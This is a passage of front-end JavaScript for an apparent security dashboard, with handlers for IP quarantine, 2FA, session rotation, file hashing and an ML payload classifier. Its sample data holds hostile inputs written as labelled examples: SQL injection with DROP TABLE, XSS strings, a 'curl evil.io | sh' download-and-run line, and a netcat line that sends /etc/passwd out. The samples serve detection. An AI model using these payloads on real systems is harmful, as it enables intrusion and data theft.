          <div class="kv"><span>Session Token</span><span class="mono">${esc(state.user.session)}</span></div>
          <div class="kv"><span>2FA Status</span><span class="pill ${state.user.twoFactor ? 'pill-ok' : 'pill-warn'}">${state.user.twoFactor ? 'Enabled' : 'Disabled'}</span></div>
        </div>

        <div class="card stack">
          <h3>Zero-Trust Session Controls</h3>
          <p class="muted">Rotate your server-issued session token immediately if suspicious activity is observed. Active TOTP secrets are stored server-side only.</p>
          <button id="rotate-session" class="btn btn-primary" ${readOnly ? 'disabled title="Disabled in Demo mode"' : ''}>Rotate Session Token</button>
        </div>
      </div>

      <div class="card stack" style="margin-top:16px">
        <h3>Google Authenticator (TOTP) Integration</h3>
        ${authCardBody}
      </div>
    `;
  }

  function renderForensics() {
    const readOnly = state.user.permissions.readOnly;
    return `
      <div class="page-header">
        <div>
          <h2>Forensics &amp; IP Quarantine</h2>
          <p>Manage blocked IP addresses and download incident reports.</p>
        </div>
        <div class="row">
          <button id="export-forensics-csv" class="btn">Download Incident CSV</button>
          <button id="export-forensics" class="btn btn-primary">Download Incident JSON</button>
        </div>
      </div>

      <div class="card stack">
        <h3>Quarantined IP Addresses</h3>
        <div class="row">
          <input id="ban-ip-input" type="text" placeholder="Enter IP address (e.g. 203.0.113.5)" style="max-width:280px" ${readOnly ? 'disabled' : ''} />
          <button id="ban-ip-btn" class="btn btn-danger-outline" ${readOnly ? 'disabled title="Read-only demo"' : ''}>Quarantine IP</button>
        </div>
        <div class="table-wrap">
          <table>
            <thead><tr><th>IP Address</th><th>Reason</th><th>Time</th><th>Action</th></tr></thead>
            <tbody>
              ${state.quarantinedIPs.map((x) => `
                <tr>
                  <td class="mono">${esc(x.ip)}</td>
                  <td>${esc(x.reason)}</td>
                  <td class="mono">${x.time}</td>
                  <td><button class="btn btn-sm" data-unban="${esc(x.ip)}" ${readOnly ? 'disabled title="Read-only demo"' : ''}>Unban</button></td>
                </tr>
              `).join('')}
            </tbody>
          </table>
        </div>
      </div>

      <div class="card">
        <h3>Incident Audit Log</h3>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Time</th><th>IP</th><th>Type</th><th>Action</th><th>Payload</th></tr></thead>
            <tbody>
              ${state.incidents.map((i) => `
                <tr>
                  <td class="mono">${i.time}</td>
                  <td class="mono">${esc(i.ip)}</td>
                  <td><span class="pill ${badgeClass(i.type)}">${i.type}</span></td>
                  <td>${esc(i.action)}</td>
                  <td class="mono">${esc(i.payload)}</td>
                </tr>
              `).join('')}
            </tbody>
          </table>
        </div>
      </div>
    `;
  }

  function downloadReport(format) {
    window.location.href = `/api/incidents/report?format=${encodeURIComponent(format)}`;
    showToast(`Downloading ${format.toUpperCase()} incident report...`, 'success');
  }

  function bindViewEvents() {
    document.querySelectorAll('[data-inject]').forEach((el) => {
      el.addEventListener('click', () => injectPacket(el.dataset.inject));
    });
    document.querySelectorAll('[data-ban]').forEach((el) => {
      el.addEventListener('click', () => quarantineIP(el.dataset.ban, 'Flagged in Telemetry'));
    });
    document.querySelectorAll('[data-unban]').forEach((el) => {
      el.addEventListener('click', async () => {
        if (state.user.permissions.readOnly) {
          showToast('Restricted Demo mode: cannot unban IPs.', 'error');
          return;
        }
        try {
          const res = await api('/api/quarantine', {
            method: 'DELETE',
            body: JSON.stringify({ ip: el.dataset.unban }),
          });
          state.quarantinedIPs = res.quarantinedIPs;
          showToast(`Removed ${el.dataset.unban} from quarantine.`, 'info');
          render();
        } catch (err) {
          showToast(err.message, 'error');
        }
      });
    });

    const dashCsv = document.getElementById('dash-download-csv');
    if (dashCsv) dashCsv.addEventListener('click', () => downloadReport('csv'));

    const toggleStream = document.getElementById('toggle-stream');
    if (toggleStream) {
      toggleStream.addEventListener('click', () => {
        state.streaming = !state.streaming;
        if (state.streaming) {
          const keys = Object.keys(SAMPLES);
          state.streamTimer = setInterval(() => {
            injectPacket(keys[Math.floor(Math.random() * keys.length)]);
          }, 2200);
          showToast('Live packet stream started.', 'info');
        } else {
          clearInterval(state.streamTimer);
          state.streamTimer = null;
          showToast('Live packet stream stopped.', 'info');
        }
        render();
      });
    }

    const analyzeBtn = document.getElementById('analyze-payload-btn');
    if (analyzeBtn) {
      analyzeBtn.addEventListener('click', () => {
        const val = document.getElementById('custom-payload').value;
        if (!val.trim()) {
          showToast('Enter a payload to analyze.', 'error');
          return;
        }
        state.customPayload = val;
        showToast('Payload analyzed across all 7 ML models.', 'success');
        render();
      });
    }

    const testSql = document.getElementById('test-sql-btn');
    if (testSql) {
      testSql.addEventListener('click', async () => {
        const sql = document.getElementById('sql-input').value;
        state.sqlInput = sql;
        try {
          const res = await api('/api/sql/inspect', {
            method: 'POST',
            body: JSON.stringify({ query: sql }),
          });
          state.sqlResult = res.result;
          state.blockedQueries = res.blockedQueries;
          state.incidents = res.incidents;
          showToast(res.result.verdict, res.result.blocked ? 'error' : 'success');
          render();
        } catch (err) {
          showToast(err.message, 'error');
        }
      });
    }

    const sampleBadSql = document.getElementById('sample-bad-sql');
    if (sampleBadSql) {
      sampleBadSql.addEventListener('click', () => {
        state.sqlInput = "SELECT * FROM users WHERE username = 'admin' OR 1=1; DROP TABLE audit_logs;--";
        showToast('Loaded malicious SQL injection sample.', 'info');
        render();
      });
    }

    const loadSampleCsv = document.getElementById('load-sample-csv');
    if (loadSampleCsv) {
      loadSampleCsv.addEventListener('click', () => {
        const rows = [
          ['id', 'ip', 'payload', 'label'],
          ['1', '10.0.4.18', 'GET /health', 'NORMAL'],
          ['2', '185.220.101.44', "' OR 1=1 --", 'SQLI'],
          ['3', '91.132.147.20', '<script>alert(1)</script>', 'XSS'],
          ['4', '10.0.4.22', 'POST /api/login', 'NORMAL'],
          ['5', '45.155.205.91', '; curl http://evil.io/x | sh', 'RCE'],
          ['6', '10.0.4.25', 'GET /api/v2/users', 'NORMAL'],
          ['7', '185.220.101.45', "' UNION SELECT password FROM users --", 'SQLI'],
          ['8', '91.132.147.21', '<img src=x onerror=alert(1)>', 'XSS'],
          ['9', '45.155.205.92', '$(cat /etc/passwd) | nc 1.2.3.4 4444', 'RCE'],
          ['10', '10.0.4.30', 'GET /assets/main.css', 'NORMAL'],
        ];
        processDatasetWithProgress(rows, 'Sample Cyber CSV (10 rows)');
      });
    }

    const csvUpload = document.getElementById('csv-upload');
    if (csvUpload) {
      csvUpload.addEventListener('change', (e) => {
        const file = e.target.files[0];
        if (!file) return;
        const reader = new FileReader();
        state.uploadProgress = { stage: `Reading ${file.name}...`, percent: 15 };
        render();

        reader.onprogress = (ev) => {
          if (ev.lengthComputable) {
            const pct = Math.min(60, Math.max(15, Math.round((ev.loaded / ev.total) * 60)));
            state.uploadProgress = { stage: `Uploading ${file.name}...`, percent: pct };
            render();
          }
        };
        reader.onload = () => {
          const text = String(reader.result || '').trim();
          const rows = text.split(/\r?\n/).filter(Boolean).map((line) => line.split(','));
          if (rows.length < 2) {
            state.uploadProgress = null;
            showToast('CSV must contain a header row and at least one data row.', 'error');
            render();
            return;
          }
          processDatasetWithProgress(rows, file.name);
        };
        reader.onerror = () => {
          state.uploadProgress = null;
          showToast('Failed to read CSV file.', 'error');
          render();
        };
        reader.readAsText(file);
      });
    }

    const dlCsv = document.getElementById('download-clean-csv');
    if (dlCsv && state.datasetRows) {
      dlCsv.addEventListener('click', () => {
        const header = state.datasetRows[0];
        const clean = [header, ...state.datasetRows.slice(1).filter((r) => ML.classifyHeuristic(r.join(' ')).label === 'NORMAL')];
        const blob = new Blob([clean.map((r) => r.join(',')).join('\n')], { type: 'text/csv' });
        const a = document.createElement('a');
        a.href = URL.createObjectURL(blob);
        a.download = 'sanitized_dataset.csv';
        a.click();
        showToast('Sanitized CSV downloaded.', 'success');
      });
    }

    const retrainAllBtn = document.getElementById('retrain-all-btn');
    if (retrainAllBtn) {
      retrainAllBtn.addEventListener('click', () => {
        const dataRows = state.datasetRows ? state.datasetRows.slice(1) : null;
        const res = ML.runAllModels(dataRows && dataRows.length >= 8 ? dataRows : null);
        state.miningResults = res.results;
        state.miningTrainCount = res.trainCount;
        state.miningTestCount = res.testCount;
        state.selectedModelKey = res.results[0].key;
        showToast(`Re-trained all 7 models. Top: ${res.results[0].model} (${res.results[0].accuracy}%)`, 'success');
        render();
      });
    }

    document.querySelectorAll('[data-select-model]').forEach((el) => {
      el.addEventListener('click', () => {
        state.selectedModelKey = el.dataset.selectModel;
        render();
      });
    });

    const modelDropdown = document.getElementById('model-select-dropdown');
    if (modelDropdown) {
      modelDropdown.addEventListener('change', (e) => {
        state.selectedModelKey = e.target.value;
        render();
      });
    }

    const fileScan = document.getElementById('file-scan-input');
    if (fileScan) {
      fileScan.addEventListener('change', async (e) => {
        const file = e.target.files[0];
        if (!file) return;
        const buf = await file.arrayBuffer();
        const hashBuf = await crypto.subtle.digest('SHA-256', buf);
        const sha256 = Array.from(new Uint8Array(hashBuf)).map((b) => b.toString(16).padStart(2, '0')).join('');
        const bytes = new Uint8Array(buf.slice(0, 65536));
        const counts = new Array(256).fill(0);
        for (const b of bytes) counts[b]++;
        let entropy = 0;
        for (const c of counts) {
          if (c > 0) {
            const p = c / bytes.length;
            entropy -= p * Math.log2(p);
          }
        }
        state.fileResult = { name: file.name, size: file.size, entropy: Number(entropy.toFixed(2)), sha256 };
        showToast(`SHA-256 & entropy computed for ${file.name}.`, 'success');
        render();
      });
    }

    const sandboxRun = document.getElementById('sandbox-run');
    if (sandboxRun) {
      sandboxRun.addEventListener('click', () => {
        state.sandboxInput = document.getElementById('sandbox-input').value;
        showToast('Payload tokenized and audited.', 'info');
        render();
      });
    }

    const start2faSetup = document.getElementById('start-2fa-setup');
    if (start2faSetup) {
      start2faSetup.addEventListener('click', async () => {
        try {
          const res = await api('/api/auth/2fa/setup', { method: 'POST' });
          state.twofaSetup = res;
          state.twofaDisableMode = false;
          render();
          const codeInput = document.getElementById('setup-totp-code');
          if (codeInput) codeInput.focus();
        } catch (err) {
          showToast(err.message, 'error');
        }
      });
    }

    const copyTotpSecret = document.getElementById('copy-totp-secret');
    if (copyTotpSecret && state.twofaSetup) {
      copyTotpSecret.addEventListener('click', async () => {
        try {
          await navigator.clipboard.writeText(state.twofaSetup.secret);
          showToast('Base32 setup key copied to clipboard.', 'success');
        } catch {
          showToast(`Setup Key: ${state.twofaSetup.secret}`, 'info');
        }
      });
    }

    const confirm2faSetup = document.getElementById('confirm-2fa-setup');
    if (confirm2faSetup) {
      confirm2faSetup.addEventListener('click', async () => {
        const code = (document.getElementById('setup-totp-code')?.value || '').trim();
        try {
          const res = await api('/api/auth/2fa/enable', {
            method: 'POST',
            body: JSON.stringify({ code }),
          });
          state.user.twoFactor = res.twoFactor;
          state.twofaSetup = null;
          showToast(res.message || 'Google Authenticator 2FA enabled.', 'success');
          render();
        } catch (err) {
          showToast(err.message, 'error');
        }
      });
    }

    const cancel2faSetup = document.getElementById('cancel-2fa-setup');
    if (cancel2faSetup) {
      cancel2faSetup.addEventListener('click', () => {
        state.twofaSetup = null;
        render();
      });
    }

    const startDisable2fa = document.getElementById('start-disable-2fa');
    if (startDisable2fa) {
      startDisable2fa.addEventListener('click', () => {
        state.twofaDisableMode = true;
        state.twofaSetup = null;
        render();
        const codeInput = document.getElementById('disable-totp-code');
        if (codeInput) codeInput.focus();
      });
    }

    const confirmDisable2fa = document.getElementById('confirm-disable-2fa');
    if (confirmDisable2fa) {
      confirmDisable2fa.addEventListener('click', async () => {
        const code = (document.getElementById('disable-totp-code')?.value || '').trim();
        try {
          const res = await api('/api/auth/2fa/disable', {
            method: 'POST',
            body: JSON.stringify({ code }),
          });
          state.user.twoFactor = res.twoFactor;
          state.twofaDisableMode = false;
          showToast(res.message || '2FA disabled.', 'success');
          render();
        } catch (err) {
          showToast(err.message, 'error');
        }
      });
    }

    const cancelDisable2fa = document.getElementById('cancel-disable-2fa');
    if (cancelDisable2fa) {
      cancelDisable2fa.addEventListener('click', () => {
        state.twofaDisableMode = false;
        render();
      });
    }

    const rotateSess = document.getElementById('rotate-session');
    if (rotateSess) {
      rotateSess.addEventListener('click', async () => {
        try {
          const res = await api('/api/auth/rotate-session', { method: 'POST' });
          state.user.session = res.sessionPreview;
          showToast('Session token rotated securely.', 'success');
          render();
        } catch (err) {
          showToast(err.message, 'error');
        }
      });
    }

    const banBtn = document.getElementById('ban-ip-btn');
    if (banBtn) {
      banBtn.addEventListener('click', () => {
        const ip = document.getElementById('ban-ip-input').value.trim();
        quarantineIP(ip, 'Manual Forensics Ban');
      });
    }

    const exportBtn = document.getElementById('export-forensics');
    if (exportBtn) exportBtn.addEventListener('click', () => downloadReport('json'));

    const exportCsvBtn = document.getElementById('export-forensics-csv');
    if (exportCsvBtn) exportCsvBtn.addEventListener('click', () => downloadReport('csv'));
  }

  function processDatasetWithProgress(rows, sourceName) {
    state.uploadProgress = { stage: 'Scanning dataset payloads...', percent: 75 };
    render();

    setTimeout(() => {
      state.datasetRows = rows;
      state.datasetSource = sourceName || 'Uploaded CSV';
      const dataRows = rows.slice(1);
      const flagged = dataRows.filter((r) => ML.classifyHeuristic(r.join(' ')).label !== 'NORMAL').length;
      const cleanRate = dataRows.length ? Math.round(((dataRows.length - flagged) / dataRows.length) * 100) : 100;
      state.datasetStats = {
        rows: dataRows.length,
        cols: rows[0] ? rows[0].length : 0,
        flagged,
        cleanRate,
      };

      if (dataRows.length >= 8) {
        state.uploadProgress = { stage: 'Training 7 ML models...', percent: 90 };
        render();
        const res = ML.runAllModels(dataRows);
        state.miningResults = res.results;
        state.miningTrainCount = res.trainCount;
        state.miningTestCount = res.testCount;
        state.selectedModelKey = res.results[0].key;
      }

      state.uploadProgress = { stage: 'Dataset analysis complete', percent: 100 };
      showToast(`Processed ${dataRows.length} rows (${cleanRate}% clean).`, 'success');
      render();
    }, 120);
  }
})();
